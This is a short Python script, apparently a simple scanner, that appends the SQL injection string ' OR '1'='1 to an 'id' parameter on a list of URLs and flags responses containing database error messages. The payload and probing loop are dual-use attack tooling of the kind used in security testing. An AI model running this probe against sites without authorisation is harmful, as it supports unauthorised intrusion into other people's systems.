import requests
from colorama import Fore

payload = "' OR '1'='1"

errors = [
    "sql syntax",
    "mysql_fetch",
    "ORA-01756",
    "SQLite/JDBCDriver",
    "SQLSTATE"
]

def scan_sqli(urls):
    for url in urls:
        try:
            target = f"{url}?id={payload}"

            response = requests.get(target, timeout=15)

            for error in errors:
                if error.lower() in response.text.lower():
                    print(Fore.RED + f"[!] Possible SQL Injection Found: {target}")

        except:
            pass
